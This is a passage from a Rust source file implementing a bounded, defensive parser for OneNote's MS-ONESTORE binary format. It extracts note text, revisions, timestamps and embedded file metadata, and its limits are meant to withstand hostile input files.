//! Pure-Rust `[MS-ONESTORE]` and `[MS-ONE]` binary revision store parser.
//!
//! Implements strict header validation, bounded `FileNodeListFragment` chain
//! traversal with cycle detection, revision-aware `PropertySet` extraction
//! (current vs. historical/deleted revisions), and `FileDataStoreObject`
//! embedded payload analysis.

use sha2::{Digest, Sha256};
use std::{
    collections::{HashMap, HashSet},
    sync::atomic::{AtomicBool, Ordering},
};
use thiserror::Error;

/// Exact 1024-byte MS-ONESTORE header length.
pub const HEADER_LEN: usize = 1024;

/// `{7B5C52E4-D88C-4DA7-AEB1-5378D02996D3}` (`.one` section file).
pub const GUID_FILE_TYPE_SECTION: [u8; 16] = [
    0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96, 0xD3,
];

/// `{43FF2FA1-EFD9-4C76-9EE2-10EA5722765F}` (`.onetoc2` table of contents file).
pub const GUID_FILE_TYPE_TOC: [u8; 16] = [
    0xA1, 0x2F, 0xFF, 0x43, 0xD9, 0xEF, 0x76, 0x4C, 0x9E, 0xE2, 0x10, 0xEA, 0x57, 0x22, 0x76, 0x5F,
];

/// `{109ADD3F-911B-49F5-A5D0-1791EDC8AED8}` (MS-ONESTORE revision store format).
pub const GUID_FILE_FORMAT_ONESTORE: [u8; 16] = [
    0x3F, 0xDD, 0x9A, 0x10, 0x1B, 0x91, 0xF5, 0x49, 0xA5, 0xD0, 0x17, 0x91, 0xED, 0xC8, 0xAE, 0xD8,
];

/// `{BDC15E72-A1FA-424C-8C35-380923484863}` (`FileDataStoreObject` header GUID).
pub const GUID_FILE_DATA_STORE_HEADER: [u8; 16] = [
    0x72, 0x5E, 0xC1, 0xBD, 0xFA, 0xA1, 0x4C, 0x42, 0x8C, 0x35, 0x38, 0x09, 0x23, 0x48, 0x48, 0x63,
];

/// `{71FBA722-0F79-4A0B-BB13-899256426B24}` (`FileDataStoreObject` footer GUID).
pub const GUID_FILE_DATA_STORE_FOOTER: [u8; 16] = [
    0x22, 0xA7, 0xFB, 0x71, 0x79, 0x0F, 0x0B, 0x4A, 0xBB, 0x13, 0x89, 0x92, 0x56, 0x42, 0x6B, 0x24,
];

/// `FileNodeListHeader.uintMagic` (`[MS-ONESTORE]` 2.4.2).
pub const FILE_NODE_LIST_HEADER_MAGIC: u64 = 0xA456_7AB1_F5F7_F4C4;

/// `FileNodeListFragment.footer` (`[MS-ONESTORE]` 2.4.1).
pub const FILE_NODE_LIST_FOOTER_MAGIC: u64 = 0x8BC2_15C3_8233_BA4B;

// `[MS-ONESTORE]` Section 2.4.3 FileNodeID values.
pub const FND_OBJECT_SPACE_MANIFEST_ROOT: u16 = 0x004;
pub const FND_OBJECT_SPACE_MANIFEST_LIST_REF: u16 = 0x008;
pub const FND_OBJECT_SPACE_MANIFEST_LIST_START: u16 = 0x00C;
pub const FND_REVISION_MANIFEST_LIST_REF: u16 = 0x010;
pub const FND_REVISION_MANIFEST_LIST_START: u16 = 0x014;
pub const FND_REVISION_MANIFEST_START4: u16 = 0x01B;
pub const FND_REVISION_MANIFEST_END: u16 = 0x01C;
pub const FND_REVISION_MANIFEST_START6: u16 = 0x01E;
pub const FND_REVISION_MANIFEST_START7: u16 = 0x01F;
pub const FND_GLOBAL_ID_TABLE_START: u16 = 0x021;
pub const FND_GLOBAL_ID_TABLE_START2: u16 = 0x022;
pub const FND_GLOBAL_ID_TABLE_ENTRY: u16 = 0x024;
pub const FND_GLOBAL_ID_TABLE_ENTRY2: u16 = 0x025;
pub const FND_GLOBAL_ID_TABLE_ENTRY3: u16 = 0x026;
pub const FND_GLOBAL_ID_TABLE_END: u16 = 0x028;
pub const FND_OBJECT_DECLARATION_WITH_REF_COUNT: u16 = 0x02D;
pub const FND_OBJECT_DECLARATION_WITH_REF_COUNT2: u16 = 0x02E;
pub const FND_ROOT_OBJECT_REFERENCE2: u16 = 0x059;
pub const FND_ROOT_OBJECT_REFERENCE3: u16 = 0x05A;
pub const FND_REVISION_ROLE_DECLARATION: u16 = 0x05C;
pub const FND_REVISION_ROLE_AND_CONTEXT_DECLARATION: u16 = 0x05D;
pub const FND_OBJECT_DECLARATION_FILE_DATA3_REF_COUNT: u16 = 0x072;
pub const FND_OBJECT_DECLARATION_FILE_DATA3_LARGE_REF_COUNT: u16 = 0x073;
pub const FND_FILE_DATA_STORE_LIST_REF: u16 = 0x094;
pub const FND_FILE_DATA_STORE_OBJECT_REF: u16 = 0x09C;
pub const FND_OBJECT_DECLARATION2_REF_COUNT: u16 = 0x0A4;
pub const FND_OBJECT_DECLARATION2_LARGE_REF_COUNT: u16 = 0x0A5;
pub const FND_OBJECT_GROUP_LIST_REF: u16 = 0x0B0;
pub const FND_OBJECT_GROUP_START: u16 = 0x0B4;
pub const FND_OBJECT_GROUP_END: u16 = 0x0B8;
pub const FND_READ_ONLY_OBJECT_DECLARATION2_REF_COUNT: u16 = 0x0C4;
pub const FND_READ_ONLY_OBJECT_DECLARATION2_LARGE_REF_COUNT: u16 = 0x0C5;
pub const FND_CHUNK_TERMINATOR: u16 = 0x0FF;

// `[MS-ONE]` Section 2.1.13 JCID constants.
pub const JCID_SECTION_NODE: u32 = 0x0006_0007;
pub const JCID_PAGE_SERIES_NODE: u32 = 0x0006_0008;
pub const JCID_PAGE_NODE: u32 = 0x0006_000B;
pub const JCID_OUTLINE_NODE: u32 = 0x0006_000C;
pub const JCID_OUTLINE_ELEMENT_NODE: u32 = 0x0006_000D;
pub const JCID_RICH_TEXT_OE_NODE: u32 = 0x0006_000E;
pub const JCID_IMAGE_NODE: u32 = 0x0006_0011;
pub const JCID_TITLE_NODE: u32 = 0x0006_002C;
pub const JCID_PAGE_MANIFEST_NODE: u32 = 0x0002_0030;
pub const JCID_EMBEDDED_FILE_NODE: u32 = 0x0006_0035;
pub const JCID_PAGE_METADATA: u32 = 0x0006_0037;
pub const JCID_SECTION_METADATA: u32 = 0x0006_0038;
pub const JCID_REVISION_METADATA: u32 = 0x0006_003C;
pub const JCID_READ_ONLY_AUTHOR: u32 = 0x0012_0001;

// `[MS-ONE]` Section 2.1.12 / 2.2 PropertyID constants.
pub const PRID_CREATION_TIME_STAMP_TIME32: u32 = 0x1400_1C04;
pub const PRID_TOPOLOGY_CREATION_TIME_STAMP: u32 = 0x1800_1C12;
pub const PRID_LAST_MODIFIED_TIME_STAMP: u32 = 0x1800_1C13;
pub const PRID_LAST_MODIFIED_TIME_TIME32: u32 = 0x1400_1C14;
pub const PRID_ELEMENT_CHILD_NODES: u32 = 0x2400_1C1F;
pub const PRID_CONTENT_CHILD_NODES: u32 = 0x2400_1C20;
pub const PRID_RICH_EDIT_TEXT_UNICODE: u32 = 0x1C00_1C22;
pub const PRID_TITLE_OID: u32 = 0x2000_1C30;
pub const PRID_EMBEDDED_FILE_NAME: u32 = 0x1C00_1C3B;
pub const PRID_SOURCE_FILEPATH: u32 = 0x1C00_1C3C;
pub const PRID_PICTURE_CONTAINER: u32 = 0x2000_1C3E;
pub const PRID_EMBEDDED_FILE_CONTAINER: u32 = 0x2000_1C3F;
pub const PRID_AUTHOR_STRING: u32 = 0x1C00_1C66;
pub const PRID_AUTHOR_OID: u32 = 0x2000_1C67;
pub const PRID_IMAGE_FILENAME: u32 = 0x1C00_1CB2;
pub const PRID_AUTHOR_MOST_RECENT_STRING: u32 = 0x1C00_1D75;
pub const PRID_AUTHOR_MOST_RECENT_OID: u32 = 0x2000_1D75;
pub const PRID_CREATION_TIME_STAMP_FILETIME: u32 = 0x1800_1D7A;
pub const PRID_CACHED_TITLE_STRING: u32 = 0x1C00_1D94;
pub const PRID_CACHED_TITLE_STRING_FROM_GEN: u32 = 0x1C00_1D9C;
pub const PRID_AUTHOR_ORIGINAL_STRING: u32 = 0x1C00_3458;
pub const PRID_RICH_EDIT_TEXT_ASCII: u32 = 0x1C00_3498;

// Strict safety bounds against hostile or adversarial files.
const MAX_FRAGMENTS_PER_LIST: usize = 4_096;
const MAX_TOTAL_FRAGMENTS: usize = 16_384;
const MAX_TOTAL_NODES: usize = 200_000;
const MAX_TRAVERSAL_DEPTH: usize = 16;
const MAX_PROPERTY_DEPTH: usize = 8;
const MAX_PROPERTIES_PER_SET: usize = 4_096;
const MAX_OID_STREAM_COUNT: usize = 65_536;
const MAX_TEXT_BYTES_PER_RUN: usize = 4 * 1024 * 1024;
const MAX_EMBEDDED_OBJECTS: usize = 4_096;

/// Seconds between 1970-01-01 and 1980-01-01 (MS-ONE Time32 epoch).
const SECONDS_1970_TO_1980: i64 = 315_532_800;

/// 100-nanosecond intervals between 1601-01-01 and 1970-01-01 (Windows FILETIME epoch).
const FILETIME_UNIX_EPOCH_TICKS: u64 = 116_444_736_000_000_000;

/// Maximum valid UNIX timestamp year we format (~year 9999).
const MAX_REASONABLE_UNIX_SECS: i64 = 253_402_300_799;

#[derive(Debug, Error, Clone, PartialEq, Eq)]
pub enum OneStoreError {
    #[error("OneNote revision store input is truncated")]
    Truncated,
    #[error("invalid MS-ONESTORE header GUID or format magic")]
    InvalidHeaderMagic,
    #[error("invalid FileNodeListFragment header magic")]
    InvalidFragmentMagic,
    #[error("invalid FileNodeListFragment footer magic")]
    InvalidFooterMagic,
    #[error("cycle detected in FileNodeListFragment chain")]
    CycleDetected,
    #[error("OneNote revision store exceeded safety traversal bounds")]
    BoundsExceeded,
    #[error("malformed FileDataStoreObject container")]
    InvalidFileDataStoreObject,
    #[error("malformed FileNode or PropertySet record")]
    MalformedNode,
    #[error("operation cancelled")]
    Cancelled,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OneStoreFileType {
    Section,
    Toc,
    CacheFragment,
    CacheEmbeddedBlob,
}

impl OneStoreFileType {
    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Section => "section",
            Self::Toc => "toc",
            Self::CacheFragment => "cache_fragment",
            Self::CacheEmbeddedBlob => "cache_embedded_blob",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct FileChunkReference {
    pub stp: u64,
    pub cb: u64,
}

impl FileChunkReference {
    pub fn is_nil_or_zero(&self) -> bool {
        (self.stp == 0 && self.cb == 0)
            || (self.stp == u64::MAX && self.cb == 0)
            || (self.stp == u32::MAX as u64 && self.cb == 0)
            || self.cb == 0
    }

    pub fn slice<'a>(&self, data: &'a [u8]) -> Result<&'a [u8], OneStoreError> {
        let start = usize::try_from(self.stp).map_err(|_| OneStoreError::Truncated)?;
        let len = usize::try_from(self.cb).map_err(|_| OneStoreError::Truncated)?;
        let end = start.checked_add(len).ok_or(OneStoreError::Truncated)?;
        data.get(start..end).ok_or(OneStoreError::Truncated)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct OneStoreHeader {
    pub file_type: OneStoreFileType,
    pub guid_file_type: [u8; 16],
    pub guid_file: [u8; 16],
    pub guid_legacy_file_version: [u8; 16],
    pub guid_file_format: [u8; 16],
    pub ffv_last_code_that_wrote_to_this_file: u32,
    pub guid_ancestor: [u8; 16],
    pub fcr_hashed_chunk_list: FileChunkReference,
    pub fcr_transaction_log: FileChunkReference,
    pub fcr_file_node_list_root: FileChunkReference,
    pub cb_expected_file_length: u64,
    pub cb_free_space_in_free_chunk_list: u64,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExtractedNote {
    pub title: Option<String>,
    pub text: String,
    pub author: Option<String>,
    pub created_at: Option<String>,
    pub modified_at: Option<String>,
    pub is_historical_revision: bool,
    pub revision_index: u32,
    pub section_guid: Option<String>,
    pub file_type: OneStoreFileType,
    pub object_space_guid: Option<String>,
    pub revision_guid: Option<String>,
    pub revision_role: Option<u32>,
    pub text_encodings: Vec<String>,
    pub byte_offset: u64,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExtractedEmbedded {
    pub filename: Option<String>,
    pub extension: Option<String>,
    pub source_filepath: Option<String>,
    pub detected_type: String,
    pub size: u64,
    pub offset: u64,
    pub payload_offset: u64,
    pub sha256: String,
    pub is_executable_or_script: bool,
    pub file_data_guid: Option<String>,
    pub section_guid: Option<String>,
    pub timestamp: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedOneNote {
    pub header: Option<OneStoreHeader>,
    pub file_type: OneStoreFileType,
    pub notes: Vec<ExtractedNote>,
    pub embedded: Vec<ExtractedEmbedded>,
    pub warnings: u64,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
struct CompactId {
    raw: u32,
}

impl CompactId {
    fn from_u32(raw: u32) -> Self {
        Self { raw }
    }

    fn resolve(&self, table: &HashMap<u32, [u8; 16]>) -> Option<ExtendedGuid> {
        let n = self.raw & 0xFF;
        let guid_index = (self.raw >> 8) & 0x00FF_FFFF;
        table.get(&guid_index).map(|&guid| ExtendedGuid { guid, n })
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
struct ExtendedGuid {
    guid: [u8; 16],
    n: u32,
}

impl ExtendedGuid {
    fn format(&self) -> String {
        format!("{}:{}", format_guid(&self.guid), self.n)
    }
}

/// Format a 16-byte Microsoft mixed-endian GUID as `{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}`.
pub fn format_guid(bytes: &[u8; 16]) -> String {
    let d1 = u32::from_le_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]);
    let d2 = u16::from_le_bytes([bytes[4], bytes[5]]);
    let d3 = u16::from_le_bytes([bytes[6], bytes[7]]);
    format!(
        "{{{:08X}-{:04X}-{:04X}-{:02X}{:02X}-{:02X}{:02X}{:02X}{:02X}{:02X}{:02X}}}",
        d1,
        d2,
        d3,
        bytes[8],
        bytes[9],
        bytes[10],
        bytes[11],
        bytes[12],
        bytes[13],
        bytes[14],
        bytes[15]
    )
}

/// Convert MS-ONE `Time32` (seconds since 1980-01-01T00:00:00Z) to RFC 3339 UTC.
pub fn time32_to_rfc3339(time32: u32) -> Option<String> {
    if time32 == 0 {
        return None;
    }
    let unix_secs = i64::from(time32).checked_add(SECONDS_1970_TO_1980)?;
    unix_secs_to_rfc3339(unix_secs)
}

/// Convert Windows `FILETIME` (100ns ticks since 1601-01-01T00:00:00Z) to RFC 3339 UTC.
pub fn filetime_to_rfc3339(ft: u64) -> Option<String> {
    if ft < FILETIME_UNIX_EPOCH_TICKS {
        return None;
    }
    let unix_secs = i64::try_from((ft - FILETIME_UNIX_EPOCH_TICKS) / 10_000_000).ok()?;
    unix_secs_to_rfc3339(unix_secs)
}

fn unix_secs_to_rfc3339(unix_secs: i64) -> Option<String> {
    if !(0..=MAX_REASONABLE_UNIX_SECS).contains(&unix_secs) {
        return None;
    }
    let days = unix_secs.div_euclid(86_400);
    let rem = unix_secs.rem_euclid(86_400);
    let hour = rem / 3_600;
    let minute = (rem % 3_600) / 60;
    let second = rem % 60;
    let (year, month, day) = civil_from_days(days);
    Some(format!(
        "{year:04}-{month:02}-{day:02}T{hour:02}:{minute:02}:{second:02}Z"
    ))
}

/// Howard Hinnant's civil-from-days algorithm (days since 1970-01-01 -> Y, M, D).
fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719_468;
    let era = z.div_euclid(146_097);
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146_096) / 365;
    let y = (yoe as i64) + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = y + i64::from(m <= 2);
    (year, m as u32, d as u32)
}

/// Parse the 1024-byte MS-ONESTORE file header.
pub fn parse_header(data: &[u8]) -> Result<OneStoreHeader, OneStoreError> {
    if data.len() < HEADER_LEN {
        return Err(OneStoreError::Truncated);
    }
    let guid_file_type = read_guid(data, 0x000)?;
    let file_type = if guid_file_type == GUID_FILE_TYPE_SECTION {
        OneStoreFileType::Section
    } else if guid_file_type == GUID_FILE_TYPE_TOC {
        OneStoreFileType::Toc
    } else {
        return Err(OneStoreError::InvalidHeaderMagic);
    };

    let guid_file_format = read_guid(data, 0x030)?;
    if guid_file_format != GUID_FILE_FORMAT_ONESTORE {
        return Err(OneStoreError::InvalidHeaderMagic);
    }

    let guid_file = read_guid(data, 0x010)?;
    let guid_legacy_file_version = read_guid(data, 0x020)?;
    let ffv_last_code_that_wrote_to_this_file = read_u32(data, 0x040)?;
    let guid_ancestor = read_guid(data, 0x080)?;
    let fcr_hashed_chunk_list = read_fcr64x32(data, 0x094)?;
    let fcr_transaction_log = read_fcr64x32(data, 0x0A0)?;
    let fcr_file_node_list_root = read_fcr64x32(data, 0x0AC)?;
    let cb_expected_file_length = read_u64(data, 0x0C4)?;
    let cb_free_space_in_free_chunk_list = read_u64(data, 0x0CC)?;

    Ok(OneStoreHeader {
        file_type,
        guid_file_type,
        guid_file,
        guid_legacy_file_version,
        guid_file_format,
        ffv_last_code_that_wrote_to_this_file,
        guid_ancestor,
        fcr_hashed_chunk_list,
        fcr_transaction_log,
        fcr_file_node_list_root,
        cb_expected_file_length,
        cb_free_space_in_free_chunk_list,
    })
}

/// Top-level entry point for parsing a `.one` revision store or offline cache blob.
///
/// When `allow_cache_blob` is `true` (e.g., `.onebin` or `OneNoteOfflineCache_Files`),
/// standalone `FileDataStoreObject` containers and standalone `FileNodeListFragment`
/// blobs are also accepted in addition to full MS-ONESTORE files.
pub fn parse_onenote_bytes(
    data: &[u8],
    allow_cache_blob: bool,
    cancelled: &AtomicBool,
) -> Result<ParsedOneNote, OneStoreError> {
    check_cancel(cancelled)?;
    if data.is_empty() {
        return Err(OneStoreError::Truncated);
    }

    // 1. Full MS-ONESTORE file?
    if data.len() >= HEADER_LEN && data[0x030..0x040] == GUID_FILE_FORMAT_ONESTORE {
        let header = parse_header(data)?;
        return parse_full_onestore(data, header, cancelled);
    }

    // 2. Offline cache blob variants (OneNoteOfflineCache_Files / .onebin).
    if allow_cache_blob {
        if data.len() >= 16 && data[..16] == GUID_FILE_DATA_STORE_HEADER {
            let embedded = parse_file_data_store_object(data, 0, None, None, None, None, None)?;
            return Ok(ParsedOneNote {
                header: None,
                file_type: OneStoreFileType::CacheEmbeddedBlob,
                notes: Vec::new(),
                embedded: vec![embedded],
                warnings: 0,
            });
        }
        if data.len() >= 36 && read_u64(data, 0)? == FILE_NODE_LIST_HEADER_MAGIC {
            return parse_standalone_fragment(data, cancelled);
        }
    }

    // Otherwise, reject via strict header validation so error code is exact.
    let _ = parse_header(data)?;
    Err(OneStoreError::InvalidHeaderMagic)
}

fn parse_full_onestore(
    data: &[u8],
    header: OneStoreHeader,
    cancelled: &AtomicBool,
) -> Result<ParsedOneNote, OneStoreError> {
    let section_guid = format_guid(&header.guid_file);
    let mut ctx = ParseContext::new(data, Some(section_guid.clone()), header.file_type, cancelled);

    if !header.fcr_file_node_list_root.is_nil_or_zero() {
        ctx.traverse_root_list(header.fcr_file_node_list_root, 0)?;
    }

    ctx.finalize(Some(header))
}

fn parse_standalone_fragment(
    data: &[u8],
    cancelled: &AtomicBool,
) -> Result<ParsedOneNote, OneStoreError> {
    if data.len() < 36 {
        return Err(OneStoreError::Truncated);
    }
    let footer_bytes = FILE_NODE_LIST_FOOTER_MAGIC.to_le_bytes();
    let frag_len = if data[data.len() - 8..] == footer_bytes {
        data.len()
    } else if let Some(rel) = find_subslice(&data[28..], &footer_bytes) {
        28 + rel + 8
    } else {
        return Err(OneStoreError::InvalidFooterMagic);
    };
    let mut ctx = ParseContext::new(data, None, OneStoreFileType::CacheFragment, cancelled);
    let root_fcr = FileChunkReference {
        stp: 0,
        cb: frag_len as u64,
    };
    ctx.traverse_root_list(root_fcr, 0)?;
    ctx.finalize(None)
}

#[derive(Debug, Clone)]
struct ParsedObject {
    oid: CompactId,
    jcid: u32,
    byte_offset: u64,
    text_utf16: Vec<String>,
    text_ascii: Vec<String>,
    cached_title: Option<String>,
    title_oid: Option<CompactId>,
    author_string: Option<String>,
    author_oid: Option<CompactId>,
    created_at: Option<String>,
    modified_at: Option<String>,
    element_children: Vec<CompactId>,
    embedded_filename: Option<String>,
    source_filepath: Option<String>,
    embedded_container_oid: Option<CompactId>,
}

#[derive(Debug, Clone)]
struct FileData3Decl {
    oid: CompactId,
    file_data_ref: String,
    extension: Option<String>,
}

#[derive(Debug, Clone)]
struct RevisionRecord {
    revision_index: u32,
    rid: Option<ExtendedGuid>,
    role: Option<u32>,
    time_creation: Option<String>,
    global_id_table: HashMap<u32, [u8; 16]>,
    objects: Vec<ParsedObject>,
    file_data_decls: Vec<FileData3Decl>,
}

impl RevisionRecord {
    fn new(revision_index: u32) -> Self {
        Self {
            revision_index,
            rid: None,
            role: None,
            time_creation: None,
            global_id_table: HashMap::new(),
            objects: Vec::new(),
            file_data_decls: Vec::new(),
        }
    }
}

#[derive(Debug, Clone)]
struct ObjectSpaceRecord {
    gosid: Option<ExtendedGuid>,
    revisions: Vec<RevisionRecord>,
    role_overrides: HashMap<ExtendedGuid, u32>,
}

impl ObjectSpaceRecord {
    fn new(gosid: Option<ExtendedGuid>) -> Self {
        Self {
            gosid,
            revisions: Vec::new(),
            role_overrides: HashMap::new(),
        }
    }
}

#[derive(Debug, Clone)]
struct FileDataStoreRef {
    guid: [u8; 16],
    fcr: FileChunkReference,
}

struct ParseContext<'a> {
    data: &'a [u8],
    section_guid: Option<String>,
    file_type: OneStoreFileType,
    cancelled: &'a AtomicBool,
    total_fragments: usize,
    total_nodes: usize,
    warnings: u64,
    object_spaces: Vec<ObjectSpaceRecord>,
    file_data_refs: Vec<FileDataStoreRef>,
    /// Standalone objects discovered outside an explicit revision manifest (e.g., cache fragments).
    loose_revision: RevisionRecord,
}

impl<'a> ParseContext<'a> {
    fn new(
        data: &'a [u8],
        section_guid: Option<String>,
        file_type: OneStoreFileType,
        cancelled: &'a AtomicBool,
    ) -> Self {
        Self {
            data,
            section_guid,
            file_type,
            cancelled,
            total_fragments: 0,
            total_nodes: 0,
            warnings: 0,
            object_spaces: Vec::new(),
            file_data_refs: Vec::new(),
            loose_revision: RevisionRecord::new(0),
        }
    }

    fn traverse_root_list(
        &mut self,
        fcr: FileChunkReference,
        depth: usize,
    ) -> Result<(), OneStoreError> {
        let nodes = self.read_file_node_list(fcr, depth)?;
        for node in nodes {
            check_cancel(self.cancelled)?;
            match node.id {
                FND_OBJECT_SPACE_MANIFEST_LIST_REF => {
                    if let Some(child_fcr) = node.fcr {
                        if !child_fcr.is_nil_or_zero() {
                            let gosid = if node.payload.len() >= 20 {
                                Some(read_extended_guid(&node.payload, 0)?)
                            } else {
                                None
                            };
                            self.traverse_object_space_manifest_list(child_fcr, gosid, depth + 1)?;
                        }
                    }
                }
                FND_REVISION_MANIFEST_LIST_REF => {
                    if let Some(child_fcr) = node.fcr {
                        if !child_fcr.is_nil_or_zero() {
                            let mut os = ObjectSpaceRecord::new(None);
                            self.traverse_revision_manifest_list(child_fcr, &mut os, depth + 1)?;
                            self.object_spaces.push(os);
                        }
                    }
                }
                FND_FILE_DATA_STORE_LIST_REF => {
                    if let Some(child_fcr) = node.fcr {
                        if !child_fcr.is_nil_or_zero() {
                            self.traverse_file_data_store_list(child_fcr, depth + 1)?;
                        }
                    }
                }
                FND_FILE_DATA_STORE_OBJECT_REF => {
                    if let Some(obj_fcr) = node.fcr {
                        if !obj_fcr.is_nil_or_zero() && node.payload.len() >= 16 {
                            let guid = read_guid(&node.payload, 0)?;
                            self.file_data_refs.push(FileDataStoreRef { guid, fcr: obj_fcr });
                        }
                    }
                }
                FND_OBJECT_DECLARATION2_REF_COUNT
                | FND_OBJECT_DECLARATION2_LARGE_REF_COUNT
                | FND_READ_ONLY_OBJECT_DECLARATION2_REF_COUNT
                | FND_READ_ONLY_OBJECT_DECLARATION2_LARGE_REF_COUNT
                | FND_OBJECT_DECLARATION_WITH_REF_COUNT
                | FND_OBJECT_DECLARATION_WITH_REF_COUNT2 => {
                    if let Some(obj) = self.decode_object_declaration(&node)? {
                        self.loose_revision.objects.push(obj);
                    }
                }
                FND_OBJECT_DECLARATION_FILE_DATA3_REF_COUNT
                | FND_OBJECT_DECLARATION_FILE_DATA3_LARGE_REF_COUNT => {
                    if let Some(decl) = decode_file_data3_decl(&node)? {
                        self.loose_revision.file_data_decls.push(decl);
                    }
                }
                _ => {}
            }
        }
        Ok(())
    }

    fn traverse_object_space_manifest_list(
        &mut self,
        fcr: FileChunkReference,
        mut gosid: Option<ExtendedGuid>,
        depth: usize,
    ) -> Result<(), OneStoreError> {
        let nodes = self.read_file_node_list(fcr, depth)?;
        let mut rev_list_refs = Vec::new();
        for node in nodes {
            check_cancel(self.cancelled)?;
            match node.id {
                FND_OBJECT_SPACE_MANIFEST_LIST_START => {
                    if gosid.is_none() && node.payload.len() >= 20 {
                        gosid = Some(read_extended_guid(&node.payload, 0)?);
                    }
                }
                FND_REVISION_MANIFEST_LIST_REF => {
                    if let Some(child_fcr) = node.fcr {
                        if !child_fcr.is_nil_or_zero() {
                            rev_list_refs.push(child_fcr);
                        }
                    }
                }
                _ => {}
            }
        }

        let mut os = ObjectSpaceRecord::new(gosid);
        for rev_fcr in rev_list_refs {
            self.traverse_revision_manifest_list(rev_fcr, &mut os, depth + 1)?;
        }
        self.object_spaces.push(os);
        Ok(())
    }

    fn traverse_revision_manifest_list(
        &mut self,
        fcr: FileChunkReference,
        os: &mut ObjectSpaceRecord,
        depth: usize,
    ) -> Result<(), OneStoreError> {
        let nodes = self.read_file_node_list(fcr, depth)?;
        let mut current_rev: Option<RevisionRecord> = None;

        for node in nodes {
            check_cancel(self.cancelled)?;
            match node.id {
                FND_REVISION_MANIFEST_LIST_START => {
                    if os.gosid.is_none() && node.payload.len() >= 20 {
                        os.gosid = Some(read_extended_guid(&node.payload, 0)?);
                    }
                }
                FND_REVISION_MANIFEST_START4
                | FND_REVISION_MANIFEST_START6
                | FND_REVISION_MANIFEST_START7 => {
                    if let Some(prev) = current_rev.take() {
                        os.revisions.push(prev);
                    }
                    let rev_index = os.revisions.len() as u32;
                    let mut rev = RevisionRecord::new(rev_index);
                    if node.payload.len() >= 40 {
                        rev.rid = Some(read_extended_guid(&node.payload, 0)?);
                    }
                    if node.id == FND_REVISION_MANIFEST_START4 && node.payload.len() >= 52 {
                        let ft = read_u64(&node.payload, 40)?;
                        rev.time_creation = filetime_to_rfc3339(ft);
                        rev.role = Some(read_u32(&node.payload, 48)?);
                    } else if (node.id == FND_REVISION_MANIFEST_START6
                        || node.id == FND_REVISION_MANIFEST_START7)
                        && node.payload.len() >= 44
                    {
                        rev.role = Some(read_u32(&node.payload, 40)?);
                    }
                    current_rev = Some(rev);
                }
                FND_REVISION_MANIFEST_END => {
                    if let Some(rev) = current_rev.take() {
                        os.revisions.push(rev);
                    }
                }
                FND_REVISION_ROLE_DECLARATION | FND_REVISION_ROLE_AND_CONTEXT_DECLARATION => {
                    if node.payload.len() >= 24 {
                        let rid = read_extended_guid(&node.payload, 0)?;
                        let role = read_u32(&node.payload, 20)?;
                        os.role_overrides.insert(rid, role);
                    }
                }
                FND_GLOBAL_ID_TABLE_ENTRY => {
                    if let Some(rev) = current_rev.as_mut() {
                        if node.payload.len() >= 20 {
                            let idx = read_u32(&node.payload, 0)?;
                            let guid = read_guid(&node.payload, 4)?;
                            rev.global_id_table.insert(idx, guid);
                        }
                    }
                }
                FND_GLOBAL_ID_TABLE_ENTRY2 => {
                    if let Some(rev) = current_rev.as_mut() {
                        if node.payload.len() >= 8 {
                            let from = read_u32(&node.payload, 0)?;
                            let to = read_u32(&node.payload, 4)?;
                            if let Some(prev) = os.revisions.last() {
                                if let Some(&guid) = prev.global_id_table.get(&from) {
                                    rev.global_id_table.insert(to, guid);
                                }
                            }
                        }
                    }
                }
                FND_GLOBAL_ID_TABLE_ENTRY3 => {
                    if let Some(rev) = current_rev.as_mut() {
                        if node.payload.len() >= 12 {
                            let from_start = read_u32(&node.payload, 0)?;
                            let count = read_u32(&node.payload, 4)?.min(4096);
                            let to_start = read_u32(&node.payload, 8)?;
                            if let Some(prev) = os.revisions.last() {
                                for offset in 0..count {
                                    if let Some(&guid) =
                                        prev.global_id_table.get(&(from_start.wrapping_add(offset)))
                                    {
                                        rev.global_id_table
                                            .insert(to_start.wrapping_add(offset), guid);
                                    }
                                }
                            }
                        }
                    }
                }
                FND_OBJECT_GROUP_LIST_REF => {
                    if let Some(group_fcr) = node.fcr {
                        if !group_fcr.is_nil_or_zero() {
                            let rev = current_rev.get_or_insert_with(|| {
                                RevisionRecord::new(os.revisions.len() as u32)
                            });
                            self.traverse_object_group_list(group_fcr, rev, depth + 1)?;
                        }
                    }
                }
                FND_OBJECT_DECLARATION2_REF_COUNT
                | FND_OBJECT_DECLARATION2_LARGE_REF_COUNT
                | FND_READ_ONLY_OBJECT_DECLARATION2_REF_COUNT
                | FND_READ_ONLY_OBJECT_DECLARATION2_LARGE_REF_COUNT
                | FND_OBJECT_DECLARATION_WITH_REF_COUNT
                | FND_OBJECT_DECLARATION_WITH_REF_COUNT2 => {
                    if let Some(obj) = self.decode_object_declaration(&node)? {
                        let rev = current_rev.get_or_insert_with(|| {
                            RevisionRecord::new(os.revisions.len() as u32)
                        });
                        rev.objects.push(obj);
                    }
                }
                FND_OBJECT_DECLARATION_FILE_DATA3_REF_COUNT
                | FND_OBJECT_DECLARATION_FILE_DATA3_LARGE_REF_COUNT => {
                    if let Some(decl) = decode_file_data3_decl(&node)? {
                        let rev = current_rev.get_or_insert_with(|| {
                            RevisionRecord::new(os.revisions.len() as u32)
                        });
                        rev.file_data_decls.push(decl);
                    }
                }
                FND_FILE_DATA_STORE_LIST_REF => {
